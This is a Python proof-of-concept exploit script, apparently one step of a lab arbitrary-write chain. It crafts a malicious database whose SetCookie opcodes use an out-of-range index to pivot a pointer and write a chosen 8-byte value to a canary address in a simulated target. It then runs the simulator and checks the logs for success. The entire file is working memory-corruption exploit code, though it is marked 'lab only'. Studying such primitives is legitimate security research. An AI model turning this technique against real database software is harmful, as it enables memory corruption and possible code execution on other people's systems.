#!/usr/bin/env python3
"""exp_pivot8.py - step 3: 8-byte write to the canary page with one pivot.

op0: SetCookie P1=2 P2=301 P3=bswap32(CANARY_LOW-36)  -> aData' = ...|CANARY_LOW-36
op1: SetCookie P1=2 P2=0   P3=bswap32(LO)   -> 4 bytes at aData'+36      = canary+0
op2: SetCookie P1=2 P2=1   P3=bswap32(HI)   -> 4 bytes at aData'+36+4    = canary+4
op3: Halt
(i.e. after the single low32 pivot, P2=0,1,2,... writes a contiguous run of
4-byte dwords at the target: an 8-byte write needs only P2=0 and P2=1.)

Lab only (Linux x86_64, XZone sim, -no-pie).
"""
import os, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw, mkprog

WORK = os.environ.get('WORK', '/tmp/arb-write')
SIM = os.path.join(WORK, 'sim_arb')
CANARY_LOW = 0x40000000
LO = 0x55667788
HI = 0x11223344


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def main():
    ops = [
        mkprog.op('SetCookie', p1=2, p2=301, p3=bswap32(CANARY_LOW - 36)),
        mkprog.op('SetCookie', p1=2, p2=0, p3=bswap32(LO)),
        mkprog.op('SetCookie', p1=2, p2=1, p3=bswap32(HI)),
        mkprog.op('Halt'),
    ]
    pay = mkprog.make_payload(ops)
    ok, est, out = mkprog.check_framing(pay)
    print('framing ok=%s' % ok)
    db = os.path.join(WORK, 'piv8.db')
    outdb = os.path.join(WORK, 'opiv8.db')
    gen_pw.build(db, pay, 42, 1016, None)
    env = dict(os.environ, XZ_PIVOT_LOW='%x' % CANARY_LOW, NB_SETCOOKIE='1')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=60)
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in ('VACUUM main INTO', 'XZ_PIVOT', 'NBSETCOOKIE iDb=2 idx=30', 'NBSETCOOKIE iDb=2 idx=0 ', 'NBSETCOOKIE iDb=2 idx=1 ')):
            print(l[:200])
    want = '%08x' % HI + '%08x' % LO
    ok2 = ('qword=' + want) in p.stderr
    print('8-byte canary write %s (want qword=%s)' % ('OK' if ok2 else 'FAIL', want))
    return 0 if ok2 else 1


if __name__ == '__main__':
    sys.exit(main())
